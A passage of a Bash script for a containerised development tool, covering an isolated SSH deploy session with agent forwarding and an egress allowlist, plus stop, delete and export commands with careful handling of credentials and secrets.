#     adds your git identity + https credentials (the home seed), and
#     deploy_gitconfig / deploy_ssh_config / deploy_known_hosts (rw);
#   * has a tmpfs HOME; what must survive a session goes in /deploy, the
#     project's deploy STATE volume (deploy_volume), created by the first
#     deploy and reused after — never mounted in the dev container;
#   * sits on its own --internal network, whose only exit is squid with the
#     project's allowed_hosts + <project>/deploy_hosts — production goes in
#     the second, so the dev container can't reach it;
#   * runs sshd on loopback only. The host connects with
#     ProxyCommand '<engine> exec -i … socat', so it needs no published port or
#     relay, and the agent rides the ssh session — the one way to hand a
#     container your agent that works the same on Docker Desktop, Linux and podman.
# The code is shared with the dev container, which can change it at any time:
# running its scripts here runs them with your agent. Review what you run.
cmd_deploy() {
  local name="${1:-}"
  [ -n "$name" ] || die "usage: $0 deploy <project> [--agent=<socket>|--no-agent] [-- <command>…]   (or: allow|hosts|log|stop)"
  # Strict charset, not just the path check: the container name is spliced into
  # ssh's ProxyCommand, which ssh runs through a shell.
  valid_project_name "$name" || die "invalid project name: $name"
  shift
  [ -d "$(project_dir "$name")" ] || die "unknown project '$name' — run '$0 init $name' first"
  case "${1:-}" in
    allow) shift; deploy_allow "$name" "$@";;
    hosts)
      local h; h="$(deploy_hosts "$name")"
      echo "── deploy only ($(project_dir "$name")/deploy_hosts) ──"
      if [ -n "$h" ]; then printf '   %s\n' $h
      else echo "   (none — add with: $0 deploy $name allow <host>…)"; fi
      echo "── from the dev allowlist (allowed_hosts) ──"
      h="$(deploy_allowlist "$name" | grep -vxF -f <(deploy_hosts "$name"; echo) || true)"
      if [ -n "$h" ]; then printf '   %s\n' $h; else echo "   (none)"; fi;;
    log)  shift; require_engine; deploy_log "$name" "${1:-}";;
    stop)
      require_engine
      local c; c="$(deploy_container_name "$name")"
      if container_exists "$c"; then "$ENGINE" rm -f "$c" >/dev/null && ok "Removed '$c'"
      else warn "no deploy container for '$name'"; fi;;
    *) require_engine; deploy_open "$name" "$@";;
  esac
}

deploy_allow() {
  local name="$1" pdir f d nd; shift
  [ "$#" -gt 0 ] || die "usage: $0 deploy $name allow <domain|ip>…"
  pdir="$(project_dir "$name")"; f="$pdir/deploy_hosts"
  [ ! -L "$f" ] || die "$f is a symlink — refusing to use it (replace it with a regular file)"
  touch "$f"
  for d in "$@"; do
    [ -n "$(printf '%s' "$d" | tr -d '[:space:]')" ] || continue
    nd="$(normalize_allowed_host "$d")" \
      || die "invalid host '$d' (domain, .domain for subdomains, or IP — no schemes/ports/paths)"
    if grep -qxF "$nd" "$f" 2>/dev/null; then
      warn "already allowed for deploy: $nd"
    elif grep -qxF "$nd" "$pdir/allowed_hosts" 2>/dev/null; then
      warn "$nd is in the dev allowlist — deploy can already reach it"
    else
      printf '%s\n' "$nd" >> "$f"; ok "deploy host: $nd"
    fi
  done
  if resolve_engine 2>/dev/null && container_running "$EGRESS_NAME"; then
    write_egress_configs
    egress_up && ok "deploy allowlist reloaded (hot — no proxy restart)"
  else
    log "applies at the next '$0 deploy $name'"
  fi
}

deploy_log() {
  local name="$1" follow="$2" logf="$EGRESS_DATA_DIR/egress.log" prefix
  [ -f "$logf" ] || die "no egress log at $logf yet"
  prefix="$(net_subnet "$(deploy_net "$name")" 2>/dev/null | cut -d/ -f1 | sed 's/\.0*$//')"
  [ -n "$prefix" ] || die "no deploy network for '$name' yet — run '$0 deploy $name' first"
  if [ "$follow" = "-f" ]; then
    log "following deploy egress for '$name' (Ctrl-C to stop)"
    exec tail -f "$logf" | grep --line-buffered "$prefix"
  fi
  grep "$prefix" "$logf" | tail -30 || warn "no deploy egress logged yet"
}

# The host name a deploy session connects to, so ~/.ssh/config can match it:
#   Host nixenv-deploy-*
#       IdentityAgent ~/.ssh/deploy-agent.sock
# Fixed 'nixenv-' like ssh_host_alias: the user's config shouldn't depend on
# CONTAINER_PREFIX.
deploy_ssh_host() { printf 'nixenv-deploy-%s' "$1"; }

# ssh argv for a deploy session, in DEPLOY_SSH (an array: paths may hold
# spaces). The user's ~/.ssh/config applies (IdentityAgent, ForwardAgent, …),
# but ssh takes the FIRST value it sees and -o comes before the config, so
# everything the session depends on is pinned here: transport, key, host-key
# check, no ControlMaster (a 'Host *' master would let a later, unrelated
# session reuse this one), no RemoteCommand/LocalCommand.
# $3 = auto (ForwardAgent from the config, else yes) | yes | no | <socket>.
deploy_ssh_argv() {
  local name="$1" cname="$2" agent="$3" pdir fa; pdir="$(project_dir "$name")"
  DEPLOY_SSH=(ssh
    -i "$pdir/ssh/id_ed25519" -o IdentitiesOnly=yes
    -o StrictHostKeyChecking=yes -o HostKeyAlias="$(ssh_host_alias "$name")"
    -o UserKnownHostsFile="$pdir/ssh/known_hosts"
    -o ControlMaster=no -o ControlPath=none
    -o RemoteCommand=none -o PermitLocalCommand=no -o LogLevel=ERROR
    -o "ProxyCommand=$ENGINE exec -i $cname $PROFILE/bin/socat - TCP:127.0.0.1:$SSHD_PORT")
  case "$agent" in
    auto)
      # Leave it to the config when it forwards something; else forward the
      # agent ssh uses (IdentityAgent from the config, or $SSH_AUTH_SOCK).
      fa="$(ssh -G "$(deploy_ssh_host "$name")" 2>/dev/null | awk '$1 == "forwardagent" {print $2; exit}')"
      case "$fa" in ""|no) DEPLOY_SSH+=(-o ForwardAgent=yes);; esac;;
    yes|no) DEPLOY_SSH+=(-o "ForwardAgent=$agent");;
    *)      DEPLOY_SSH+=(-o "ForwardAgent=\"$agent\"");;   # quoted: -o is parsed like a config line
  esac
}

deploy_open() {
  local name="$1"; shift
  local agent="${NIXENV_DEPLOY_AGENT:-auto}" cmd; cmd=()
  while [ "$#" -gt 0 ]; do
    case "$1" in
      --agent=*) agent="${1#--agent=}";;
      --no-agent) agent=no;;
      --) shift; cmd=("$@"); break;;
      *) die "unknown option '$1' — usage: $0 deploy $name [--agent=<socket>|--no-agent] [-- <command>…]";;
    esac
    shift
  done
  case "$agent" in "~/"*) agent="$HOME/${agent#"~/"}";; esac
  case "$agent" in
    auto|yes)
      if [ -z "${SSH_AUTH_SOCK:-}" ] && \
         ! ssh -G "$(deploy_ssh_host "$name")" 2>/dev/null | grep -q '^identityagent '; then
        warn "no agent to forward: SSH_AUTH_SOCK is unset and ~/.ssh/config sets no IdentityAgent for $(deploy_ssh_host "$name") (or use --agent=<socket>)"
      fi;;
    no)  ;;
    *)   [ -S "$agent" ] || die "--agent: '$agent' is not a socket";;
  esac
  command -v ssh >/dev/null 2>&1 || die "host 'ssh' client not found"

  volume_exists || die "volume '$NIX_VOLUME' missing — run '$0 build' first"
  store_is_populated || die "shared profile not found in volume — run '$0 build' first"
  [ -f "$DEPLOY_ENTRYPOINT_FILE" ] || die "missing deploy entrypoint at $DEPLOY_ENTRYPOINT_FILE"

  local pdir cname appv appmnt _mf; pdir="$(project_dir "$name")"
  cname="$(deploy_container_name "$name")"
  appv="$(app_volume "$name")"; appmnt="$(project_app_mount "$name")"
  for _mf in app_mount allowed_hosts deploy_hosts deploy_ssh_config deploy_gitconfig deploy_known_hosts env .env.sh \
             home/.gitconfig.identity home/.gitconfig.credentials home/.git-credentials; do
    [ ! -L "$pdir/$_mf" ] || die "$pdir/$_mf is a symlink — refusing to use it (replace it with a regular file)"
  done
  valid_app_mount "$appmnt" || die "invalid app path in $pdir/app_mount"
  vol_exists "$appv" || die "no app volume '$appv' — '$0 start $name' creates it"
  if container_exists "$cname"; then
    die "a deploy session for '$name' is already open — close it, or remove a leftover one: $0 deploy $name stop"
  fi

  write_passwd_files "$pdir"
  ensure_project_ssh_key "$pdir"   # same key + pinned host key as 'ssh <project>'
  project_env_write "$name"        # <project>/env, shared with the dev container
  local deployv; deployv="$(deploy_volume "$name")"
  ensure_deploy_volume "$name" || die "could not prepare the deploy state volume '$deployv'"

  ensure_deploy_net "$name"
  local egress_env; egress_env=()
  if [ -f "$pdir/deploy_hosts" ] && [ -n "$(deploy_allowlist "$name")" ]; then
    write_egress_configs
    egress_up || die "the egress proxy did not start — the deploy container would have no network"
    egress_env=(-e NIXENV_EGRESS_PROXY="http://$EGRESS_NAME:$EGRESS_PORT")
  else
    warn "no deploy allowlist — the deploy container has NO network (enable: $0 deploy $name allow <host>…)"
  fi

  # Host-side files only: the dev container can write none of them.
  touch "$pdir/deploy_known_hosts"; chmod 600 "$pdir/deploy_known_hosts"
  local extra _g; extra=(-v "$pdir/deploy_known_hosts:/etc/nixenv/known_hosts")
  if [ -f "$pdir/deploy_ssh_config" ]; then
    extra+=(-v "$pdir/deploy_ssh_config:/etc/nixenv/deploy_ssh_config:ro")
  fi
  if [ -f "$pdir/deploy_gitconfig" ]; then
    extra+=(-v "$pdir/deploy_gitconfig:/etc/nixenv/deploy_gitconfig:ro")
  fi
  # Git identity: the seed's file (host-side, written by init/import). NOT the
  # dev home volume's: a gitconfig the dev container can write could add a
  # credential helper that would run here, next to the agent.
  if [ -f "$pdir/home/.gitconfig.identity" ]; then
    extra+=(-v "$pdir/home/.gitconfig.identity:/home/$APP_USER/.gitconfig.identity:ro")
  fi
  # Git https credentials: the SAME ones the dev container uses — its home
  # volume, at a side path; the store helper reads .git-credentials there as
  # DATA (the helper config is generated by the deploy entrypoint, nothing from
  # that volume is sourced or run). The seed's copy is the fallback: it is
  # written once by init and goes stale when the token is changed in the dev
  # container — pushes then authenticated with the old, read-only token.
  local homev; homev="$(home_volume "$name")"
  if vol_exists "$homev"; then
    extra+=(-v "$homev:/etc/nixenv/dev-home")
  fi
  if [ -f "$pdir/home/.git-credentials" ]; then
    extra+=(-v "$pdir/home/.git-credentials:/home/$APP_USER/.git-credentials")
  fi
  local harden uid gid; harden=($(container_hardening_args)); uid="$(id -u)"; gid="$(id -g)"
  log "Starting '$cname' — $appv → $appmnt, $deployv → /deploy, home on tmpfs"
  "$ENGINE" run -d --rm \
    --name "$cname" \
    --hostname "$name-deploy" \
    --network "$(deploy_net "$name")" \
    --user "$uid:$gid" \
    $(engine_userns) \
    ${harden[@]+"${harden[@]}"} \
    --tmpfs "/home/$APP_USER:rw,exec,nosuid,nodev,mode=0700,uid=$uid,gid=$gid" \
    ${egress_env[@]+"${egress_env[@]}"} \
    ${extra[@]+"${extra[@]}"} \
    -v "$NIX_VOLUME":/nix:ro \
    -v "$appv":"$appmnt" \
    -v "$deployv":/deploy \
    -v "$HOME_SKEL":/etc/nixenv/home-skel:ro \
    -v "$pdir/passwd":/etc/passwd:ro \
    -v "$pdir/group":/etc/group:ro \
    -v "$pdir/shadow":/etc/shadow:ro \
    -v "$pdir/ssh/authorized_keys":/etc/nixenv/authorized_keys:ro \
    -v "$pdir/ssh/host_ed25519_key":/etc/nixenv/ssh_host_ed25519_key:ro \
    -v "$pdir/.env.sh":/etc/nixenv/env.sh:ro \
    -v "$DEPLOY_ENTRYPOINT_FILE":/usr/local/bin/nixenv-deploy-entrypoint:ro \
    -w "$appmnt" \
    -e HOME=/home/"$APP_USER" \
    -e PROFILE="$PROFILE" \
    -e APP_USER="$APP_USER" \
    -e SSHD_PORT="$SSHD_PORT" \
    -e NIXENV_PROJECT="$name" \
    -e NIXENV_APP_MOUNT="$appmnt" \
    -e NIXENV_DEPLOY_STATE=/deploy \
    -e NIXENV_EXTRA_PROFILE="$(project_profile "$name")" \
    "$(img "$RUNTIME_IMAGE")" \
    sh /usr/local/bin/nixenv-deploy-entrypoint >/dev/null \
    || die "failed to start the deploy container"
  # From here on, whatever happens, the container (and the agent socket in
  # it) goes away with this command.
  trap '"$ENGINE" rm -f "'"$cname"'" >/dev/null 2>&1 || true' EXIT
  trap 'exit 130' INT TERM

  local i=0
  until "$ENGINE" exec "$cname" "$PROFILE/bin/socat" -u OPEN:/dev/null "TCP:127.0.0.1:$SSHD_PORT" >/dev/null 2>&1; do
    i=$((i + 1))
    if [ "$i" -gt 40 ] || ! container_running "$cname"; then
      "$ENGINE" logs "$cname" 2>&1 | tail -20 >&2 || true
      die "the deploy container's sshd did not come up"
    fi
    sleep 0.25
  done

  deploy_ssh_argv "$name" "$cname" "$agent"
  warn "$appmnt is shared with the dev container, which can change it — review scripts before running them with your agent"
  log "deploy shell for '$name' (agent: $agent) — exit to destroy the container"
  local rc=0
  if [ "${#cmd[@]}" -gt 0 ]; then
    "${DEPLOY_SSH[@]}" "$APP_USER@$(deploy_ssh_host "$name")" "${cmd[@]}" || rc=$?
  else
    "${DEPLOY_SSH[@]}" -t "$APP_USER@$(deploy_ssh_host "$name")" || rc=$?
  fi
  "$ENGINE" rm -f "$cname" >/dev/null 2>&1 || true
  trap - EXIT INT TERM
  ok "deploy container removed"
  return "$rc"
}

# =============================================================================
# stop — stop and remove a project's service container
# =============================================================================
cmd_stop() {
  require_engine
  local name="${1:-}"

  # No project → stop EVERYTHING nixenv started: all project containers and the
  # shared proxy. Matches on the container prefix, so nothing else is touched.
  if [ -z "$name" ]; then
    local all
    all="$("$ENGINE" ps -a --format '{{.Names}}' \
            | grep -E "^${CONTAINER_PREFIX}(-|__)" || true)"
    if [ -z "$all" ]; then
      warn "nothing to stop (no '${CONTAINER_PREFIX}-*' containers)"
      return 0
    fi
    log "Stopping all nixenv containers:"
    printf '   %s\n' $all
    # shellcheck disable=SC2086
    "$ENGINE" rm -f $all >/dev/null 2>&1 || true
    dashboard_refresh
    ok "Stopped $(printf '%s\n' $all | wc -l | tr -d ' ') container(s)"
    log "volumes and projects are untouched — '$0 start <project>' starts one again"
    return 0
  fi

  case "$name" in */*|.|..) die "invalid project name: $name";; esac
  local cname dname; cname="$(container_name "$name")"; dname="$(deploy_container_name "$name")"
  if container_exists "$dname"; then
    "$ENGINE" rm -f "$dname" >/dev/null && ok "Removed deploy container '$dname'"
  fi
  container_exists "$cname" || { warn "no container '$cname' (already stopped)"; return 0; }
  local rc=0
  "$ENGINE" rm -f "$cname" >/dev/null && ok "Stopped '$cname'" || rc=$?
  dashboard_refresh
  return "$rc"
}

# =============================================================================
# delete — permanently remove a project: container(s), code volume, home dir.
#          Prints the exact commands and asks for confirmation before running.
# =============================================================================
cmd_delete() {
  local name="${1:-}"
  [ -n "$name" ] || die "usage: $0 delete <project>"
  case "$name" in */*|.|..) die "invalid project name: $name";; esac
  resolve_engine || true   # host files can be removed even without an engine

  local pdir cname prof appv homev dbv deployv vols=""
  pdir="$(project_dir "$name")"
  cname="$(container_name "$name")"
  prof="$(project_profile "$name")"
  appv="$(app_volume "$name")"; homev="$(home_volume "$name")"; dbv="$(db_volume "$name")"
  deployv="$(deploy_volume "$name")"
  if [ -n "$ENGINE" ]; then
    vol_exists "$appv"    && vols="$vols $appv"
    vol_exists "$homev"   && vols="$vols $homev"
    vol_exists "$dbv"     && vols="$vols $dbv"
    vol_exists "$deployv" && vols="$vols $deployv"
  fi

  [ -d "$pdir" ] || warn "no project dir at $pdir (will still try its container/volumes)"

  log "This will PERMANENTLY delete project '$name' by running:"
  if [ -n "$ENGINE" ]; then
    echo "    $ENGINE rm -f $cname $(deploy_container_name "$name")"
    [ -n "$vols" ] && echo "    $ENGINE volume rm$vols   (app + home + databases [+ deploy state] volumes)"
    echo "    rm -f $prof*   (its extra-tooling profile, inside the store)"
  else
    warn "no container engine detected — its container/volumes won't be removed"
  fi
  echo "    rm -rf $pdir   (home seed, SSH keys, stored git credentials, port)"
  echo "    rm -f $EGRESS_DATA_DIR/captures/$name.*   (recorded traffic, if any)"
  echo "    rm -rf $(claude_profile_dir "$name")   (its Claude settings; transcripts are kept)"
  warn "This cannot be undone (including all code in the app volume)."

  printf 'Proceed? [y/N] '
  local ans=""; read -r ans || true
  case "$ans" in
    [yY]|[yY][eE][sS]) ;;
    *) warn "Aborted — nothing deleted"; return 0 ;;
  esac

  if [ -n "$ENGINE" ]; then
    "$ENGINE" rm -f "$cname" "$(deploy_container_name "$name")" >/dev/null 2>&1 || true
    [ -n "$vols" ] && "$ENGINE" volume rm $vols >/dev/null 2>&1 || true
    # Egress internal network (restricted projects): detach both proxies, then remove.
    "$ENGINE" network disconnect "$(internal_net "$name")" "$PROXY_NAME" >/dev/null 2>&1 || true
    "$ENGINE" network disconnect "$(internal_net "$name")" "$EGRESS_NAME" >/dev/null 2>&1 || true
    "$ENGINE" network rm "$(internal_net "$name")" >/dev/null 2>&1 || true
    "$ENGINE" network disconnect "$(deploy_net "$name")" "$EGRESS_NAME" >/dev/null 2>&1 || true
    "$ENGINE" network rm "$(deploy_net "$name")" >/dev/null 2>&1 || true
    volume_exists && "$ENGINE" run --rm -v "$NIX_VOLUME":/nix "$(img "$BUILDER_IMAGE")" \
      sh -c "rm -f '$prof' '$prof'-*-link" >/dev/null 2>&1 || true
  fi
  rm -rf "$pdir"
  # A re-created project of the same name must not inherit these.
  rm -rf "$(claude_profile_dir "$name")"
  # Recorded traffic ('capture') can hold its tokens and cookies.
  rm -f "$EGRESS_DATA_DIR/captures/$name.flows" "$EGRESS_DATA_DIR/captures/$name.log"
  ok "Deleted project '$name'"
}

# =============================================================================
# sync-home — refresh a project's home config into an EXISTING home volume.
#   Layers, in order, WITHOUT touching installed nvim plugins, shell history, or
#   the generated git identity/credentials:
#     1. the embedded skeleton (nvim init.lua, .zshrc, .gitconfig, starship.toml,
#        .vimrc, .ssh/config) — the shared defaults;
#     2. project-specific overrides committed in the repo at <repo>/.nixenv/home/
# =============================================================================
# export / import — move a whole project between machines, or back it up
# =============================================================================
# An archive holds the volumes (app, databases; home with --with-home; the
# deploy state volume when 'deploy' has created one) plus the portable
# host-side state. It deliberately does NOT hold:
#   * the shared Nix store — gigabytes, and fully reproducible from the project's
#     flake + flake.lock by 'build';
#   * passwd/group/shadow and port/ssh/config — generated per machine, from your
#     uid and a free port. Restoring them verbatim onto a different uid gives a
#     container whose files it cannot write, and a port that may be taken.
#   * flake/ and etc-hosts — build artefacts, rebuilt on demand.
#
# Everything ELSE under <project>/ travels (meta/<same relative path>), so a
# project's configuration survives a move: egress, ports, hosts, extra engine
# parameters, deploy settings, your extra authorized keys, the home seed and
# its git identity. Import still treats all of it as untrusted (import_meta_files).
#
# Regenerated per machine, never exported:
#   * passwd/group/shadow, port, etc-hosts, flake/ — see above;
#   * the generated ssh/ files: config and known_hosts embed this machine's port
#     and paths, and the project's keys are re-created so an archive someone
#     hands you can't come with a key they also hold;
#   * capture, capture-trust — whether THIS machine's mitmproxy CA is trusted.
#   * .env.sh — generated from env on every start/deploy;
#   * *.imported — an archive's file you declined (import_gated), kept for
#     review on THIS machine only.
EXPORT_SKIP_PATHS="passwd group shadow port etc-hosts .env.sh *.imported flake ssh/config ssh/known_hosts ssh/authorized_keys ssh/id_ed25519 ssh/id_ed25519.pub ssh/host_ed25519_key ssh/host_ed25519_key.pub capture capture-trust"
# Secrets: exported only with --with-home, like the home volume — the seed's
# credentials, and <project>/env (environment variables, typically tokens).
# Shell patterns: an editor's backup or swap file of a secret (env~, env.bak,
# .env.swp, .git-credentials~) is as secret as the file itself.
EXPORT_SECRET_PATHS="env env.* env~ .env.sw? home/.git-credentials* home/.gitconfig.credentials* home/.ssh"

# path_in_list <relative path> <list>: the path, or a dir it sits under, matches
# an entry. Entries are shell patterns (`env.*`); filename expansion is off while
# the list is split, so a pattern is never expanded against the current dir.
path_in_list() {
  local p noglob=0 hit=1
  case $- in *f*) noglob=1;; esac
  set -f
  for p in $2; do
    # shellcheck disable=SC2254  # unquoted on purpose: $p is a pattern
    case "$1" in $p|$p/*) hit=0; break;; esac
  done
  if [ "$noglob" = 0 ]; then set +f; fi
  return "$hit"
}

# Regular files under <project>/ that an export carries, one relative path per
# line. $2=1 (--with-home) adds the seed's secrets.
export_project_files() {
  local pdir="$1" with_home="${2:-0}" rel
  ( cd "$pdir" && find . -type f ) | sed 's#^\./##' | LC_ALL=C sort | while IFS= read -r rel; do
    path_in_list "$rel" "$EXPORT_SKIP_PATHS" && continue
    if [ "$with_home" != 1 ] && path_in_list "$rel" "$EXPORT_SECRET_PATHS"; then continue; fi
    printf '%s\n' "$rel"
  done
}

# Outer archive is NOT gzipped: each volume inside is already a .tar.gz, so
# compressing twice costs time and saves nothing.
export_archive_default() { printf 'nixenv-%s-%s.tar' "$1" "$(date +%Y%m%d-%H%M%S)"; }

# Turn `tar -v`'s per-file listing into ONE self-updating line, so a multi-GB
# volume doesn't look like a hang. Reads the listing on stdin and reports to
# stderr; the archive itself goes to a mounted file inside the container, so the
# container's stdout is ours to consume.
#
# awk, not a bash `read` loop: a 200k-file volume is 200k lines, and bash would
# make the progress meter the slow part. Only every PROGRESS_EVERY-th line
# touches the terminal, for the same reason.
#
# No TTY (CI, piped) → periodic whole lines instead of \r, so logs stay readable.
# NIXENV_PROGRESS=0 silences it entirely.
PROGRESS_EVERY="${PROGRESS_EVERY:-200}"
progress_count() {
  local label="$1" tty=0
  if [ "${NIXENV_PROGRESS:-1}" = 0 ]; then cat >/dev/null; return 0; fi
  # if/fi, NOT `[ -t 2 ] && tty=1`: a false test makes the list return 1, which
  # is the set -e trap this repo has already been bitten by twice.
  if [ -t 2 ]; then tty=1; fi
  awk -v label="$label" -v tty="$tty" -v every="$PROGRESS_EVERY" '
    { n++
      if (n % every == 0) {
        if (tty)                  printf "\r   %s… %d files", label, n > "/dev/stderr"
        else if (n % 5000 == 0)   printf "   %s… %d files\n", label, n > "/dev/stderr"
        fflush()
      }
    }
    END {
      if (tty) printf "\r   %s… %d files\n", label, n+0 > "/dev/stderr"
      else     printf "   %s… %d files\n",   label, n+0 > "/dev/stderr"
      fflush()
    }'
}

# Human-readable size of a path, or "?" — du's flags differ enough between
# platforms that a failure here must never abort an export.
human_size() { du -h "$1" 2>/dev/null | cut -f1 | tail -1 || printf '?'; }

# key=value, one per line. Parsed with grep/cut — NEVER sourced: the file comes
# out of an archive we did not create.
manifest_get() {
  [ -f "$1" ] || return 1
  sed -n "s/^$2=//p" "$1" | head -1
}

# --- git credentials living in the APP volume --------------------------------
# A clone URL like https://user:token@host/repo.git is written verbatim into
# .git/config, so the app volume can carry a token even when the home volume
# (the usual place for secrets) is excluded. Both helpers below run in the
# runtime image because the volume is only reachable from a container.

# Prints offending "url = https://user:pass@host" lines, or nothing.
app_git_embedded_creds() {
  local appv; appv="$(app_volume "$1")"
  vol_exists "$appv" || return 0
  "$ENGINE" run --rm -v "$appv":/app:ro "$(img "$RUNTIME_IMAGE")" \
    sh -c 'grep -hoE "url *= *https?://[^/@]+:[^/@]+@[^[:space:]]*" /app/.git/config 2>/dev/null || true' \
    2>/dev/null || true
}

# Rewrites them in place to https://host/…, leaving the credential helper to
# supply the secret. ssh://git@host is untouched: that is a username, not a
# secret. Mounts rw ON PURPOSE — used only on a just-imported volume.
app_scrub_git_creds() {
  local appv; appv="$(app_volume "$1")"
  vol_exists "$appv" || return 0
  "$ENGINE" run --rm --user "$(id -u):$(id -g)" $(engine_userns) \
    -v "$appv":/app "$(img "$RUNTIME_IMAGE")" \
    sh -c 'f=/app/.git/config; [ -f "$f" ] || exit 0
           sed -i -E "s#(url *= *https?://)[^/@]+:[^/@]+@#\\1#g" "$f"' \
    >/dev/null 2>&1 || true
}

# Prints the origin remote URL from the app volume, or nothing.
app_git_remote() {
  local appv; appv="$(app_volume "$1")"
  vol_exists "$appv" || return 0
  # Parsed with sed, NOT `git config --get`: these helpers run in the bare
  # RUNTIME_IMAGE with no /nix mounted, and debian:stable-slim has no git. A
  # `git` call here silently returns nothing, which is exactly how the import
  # credential prompt came to be skipped for an https remote.
  "$ENGINE" run --rm -v "$appv":/app:ro "$(img "$RUNTIME_IMAGE")" \
    sh -c 'sed -n "/^\[remote \"origin\"\]/,/^\[/p" /app/.git/config 2>/dev/null \
           | sed -n "s/^[[:space:]]*url[[:space:]]*=[[:space:]]*//p" | head -1' \
    2>/dev/null || true
}

# Copy specific files from the host-side home seed into the home VOLUME. Needed
# when something is written to the seed AFTER ensure_volumes has already copied
# it — importing credentials, for instance, since the clone URL is only known
# once the app volume is restored.
sync_home_files() {
  local name="$1"; shift
  local pdir homev f list=""; pdir="$(project_dir "$name")"; homev="$(home_volume "$name")"
  for f in "$@"; do [ -f "$pdir/home/$f" ] && list="$list $f"; done
  [ -n "$list" ] || return 0
  "$ENGINE" run --rm --user "$(id -u):$(id -g)" $(engine_userns) \
    -v "$homev":/home/"$APP_USER" -v "$pdir/home":/seed:ro \
    "$(img "$RUNTIME_IMAGE")" \
    sh -c 'for f in '"$list"'; do cp "/seed/$f" "/home/'"$APP_USER"'/$f" || true; done
           [ -f "/home/'"$APP_USER"'/.git-credentials" ] && chmod 600 "/home/'"$APP_USER"'/.git-credentials"
           true' >/dev/null 2>&1 || true
}

cmd_export() {
  require_engine
  local name="" force=0 out="" with_home=0
  while [ "$#" -gt 0 ]; do
    case "$1" in
      --force) force=1;;
      --with-home) with_home=1;;
      -*) die "unknown option: $1";;
      *) if [ -z "$name" ]; then name="$1"; else out="$1"; fi;;
    esac
    shift
  done
  [ -n "$name" ] || die "usage: $0 export <project> [archive.tar] [--with-home] [--force]"
  case "$name" in */*|.|..) die "invalid project name: $name";; esac
  local pdir; pdir="$(project_dir "$name")"
  [ -d "$pdir" ] || die "unknown project '$name'"
  [ -n "$out" ] || out="$(export_archive_default "$name")"
  case "$out" in /*) ;; *) out="$PWD/$out";; esac

  # A live database's files are crash-consistent AT BEST. Refuse rather than
  # hand someone an archive that restores into a corrupt cluster.
  local cname; cname="$(container_name "$name")"
  if container_running "$cname"; then
    if [ "$force" != 1 ]; then
      die "'$name' is running — stop it first so the database files are consistent:
     $0 stop $name && $0 export $name
     (or --force to snapshot it live, crash-consistent at best)"
    fi
    warn "'$name' is RUNNING — this snapshot is crash-consistent at best"
  fi
  # Same for the deploy state volume while a deploy session may be writing it.
  local dname; dname="$(deploy_container_name "$name")"
  if container_running "$dname"; then
    if [ "$force" != 1 ]; then
      die "a deploy session for '$name' is open — close it (or '$0 deploy $name stop') before exporting,
     or --force to snapshot its state volume live"
    fi
    warn "a deploy session for '$name' is open — its state is snapshotted live"
  fi

  # The app volume is in EVERY archive, so a token embedded in .git/config leaks
  # even without --with-home. Refuse rather than scrub: the remote URL is the
  # user's data, and a token in it is a hazard well beyond nixenv.
  local leak; leak="$(app_git_embedded_creds "$name")"
  if [ -n "$leak" ]; then
    if [ "$force" != 1 ]; then
      die "the app volume's .git/config embeds credentials — the archive would leak them:
     $(printf '%s' "$leak" | sed 's#:[^/@]*@#:***@#')
     Fix the remote, then re-export (git's credential helper keeps working):
       $0 ssh $name
       git remote set-url origin https://<host>/<path>.git
     …or --force to archive them anyway."
    fi
    warn "--force: archiving .git/config WITH embedded credentials"
  fi

  local stage; stage="$(mktemp -d)"
  # shellcheck disable=SC2064
  trap "rm -rf '$stage'" EXIT
  mkdir -p "$stage/nixenv-export/meta" "$stage/nixenv-export/volumes"

  local f nmeta=0
  while IFS= read -r f; do
    [ -n "$f" ] || continue
    mkdir -p "$stage/nixenv-export/meta/$(dirname "$f")"
    cp -p "$pdir/$f" "$stage/nixenv-export/meta/$f"
    nmeta=$((nmeta + 1))
  done <<EOF
$(export_project_files "$pdir" "$with_home")
EOF

  # The home volume holds ~/.ssh and ~/.git-credentials, so it is OPT-IN: the
  # default archive is safe to hand to a colleague. `import` reseeds a fresh home
  # from the skeleton, which is what most of that volume is anyway.
  local vols="app databases"
  [ "$with_home" = 1 ] && vols="app home databases"
  # The deploy state volume exists only once 'deploy' has run; carry it when it
  # does. It may hold deployment state (terraform, ansible…) — said below.
  local with_deploy=0
  if vol_exists "$(deploy_volume "$name")"; then
    vols="$vols deploy"; with_deploy=1
  fi

  local v vol
  for v in $vols; do
    case "$v" in
      app)       vol="$(app_volume "$name")";;
      home)      vol="$(home_volume "$name")";;
      databases) vol="$(db_volume "$name")";;
      deploy)    vol="$(deploy_volume "$name")";;
    esac
    if ! vol_exists "$vol"; then
      warn "volume '$vol' does not exist — skipping"
      continue
    fi
    log "Archiving $vol"
    # -v lists each file on STDOUT (the archive goes to a mounted file), which is
    # what feeds the progress line. stderr stays visible: "file changed as we read
    # it" on a --force export is exactly what you want to see.
    "$ENGINE" run --rm -v "$vol":/src:ro -v "$stage/nixenv-export/volumes":/out \
      "$(img "$RUNTIME_IMAGE")" tar -C /src -cvzf "/out/$v.tar.gz" . \
      | progress_count "archiving $v" \
      || die "failed to archive $vol"
    echo "   $v.tar.gz  $(human_size "$stage/nixenv-export/volumes/$v.tar.gz")"
  done

  {
    echo "nixenv-export=1"
    echo "version=$NIXENV_VERSION"
    echo "project=$name"
    echo "created=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
    echo "app_mount=$(project_app_mount "$name")"
    echo "source_uid=$(id -u)"
    echo "engine=$ENGINE"
    echo "home=$with_home"
    echo "deploy=$with_deploy"
  } > "$stage/nixenv-export/manifest"

  log "Writing $out"
  # COPYFILE_DISABLE: macOS tar would add a ._<file> (AppleDouble) next to
  # every file and an xattr header for each; Linux tar warns on every one.
  ( cd "$stage" && COPYFILE_DISABLE=1 tar -cf "$out" nixenv-export ) || die "failed to write $out"
  rm -rf "$stage"; trap - EXIT

  ok "Exported '$name' → $out"
  echo "   size:   $(human_size "$out")"
  echo "   holds:  $(printf '%s' "$vols" | tr ' ' '+') volumes, and $nmeta files from $pdir"
  echo "   import: $0 import $out [new-name]"
  if [ "$with_deploy" = 1 ]; then
    warn "the deploy state volume ($(deploy_volume "$name")) is included — if your deploy tools keep secrets there (terraform state…), treat the archive as a SECRET"
  fi
  if [ "$with_home" = 1 ]; then
    warn "--with-home: this archive contains ~/.ssh and git credentials, and <project>/env (volume + seed) — treat it as a SECRET"
  else
    echo "   home:   NOT included (no ssh keys or git credentials, nor <project>/env)."
    echo "           import reseeds dotfiles and asks for a git identity."
    echo "           Shell history, nvim plugins and ~/.local/bin are not kept —"
    echo "           add --with-home if you want them."
  fi
}

# Is this port spec safe to take from someone else? Bare numbers and specs that
